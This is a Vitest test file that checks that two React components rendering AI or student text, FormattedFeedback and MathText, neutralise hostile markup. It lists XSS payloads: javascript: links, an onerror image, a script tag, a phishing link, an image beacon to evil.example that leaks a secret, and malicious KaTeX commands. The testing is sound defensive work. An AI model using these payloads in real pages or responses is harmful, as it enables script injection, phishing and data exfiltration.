// @vitest-environment jsdom
import { cleanup, render } from '@testing-library/react';
import { afterEach, describe, expect, it } from 'vitest';
import { FormattedFeedback } from '../FormattedFeedback';
import MathText from '../workspace/MathText';

afterEach(cleanup);

/** AI-4: text that came out of a model (or a student's file) can never run code, load a picture or offer a link. */
const HOSTILE = [
  '[click](javascript:alert(1))',
  '![x](https://evil.example/steal?q=secret)',
  '<img src=x onerror=alert(1)>',
  '<script>alert(1)</script>',
  '<a href="https://evil.example">sign in again</a>',
  '$\\href{javascript:alert(1)}{x}$',
  '$\\url{javascript:alert(1)}$',
  '$\\includegraphics{https://evil.example/x.png}$',
  '$\\htmlStyle{position:fixed}{x}$',
  '`\\href{javascript:alert(1)}{x^2}`',
];

function expectHarmless(box: HTMLElement) {
  expect(box.querySelector('script, img, iframe, a')).toBeNull();
  for (const el of Array.from(box.querySelectorAll('*'))) {
    for (const a of Array.from(el.attributes)) {
      expect(a.name.startsWith('on')).toBe(false);
      expect(a.name === 'href' || a.name === 'src').toBe(false);
      expect(a.value).not.toMatch(/position:\s*fixed/);
    }
  }
}

describe('hostile markup in AI text', () => {
  it.each(HOSTILE)('feedback: %s', (text) => {
    expectHarmless(render(<FormattedFeedback content={text} />).container);
  });

  it.each(HOSTILE)('workspace text: %s', (text) => {
    expectHarmless(render(<MathText text={text} />).container);
  });
});
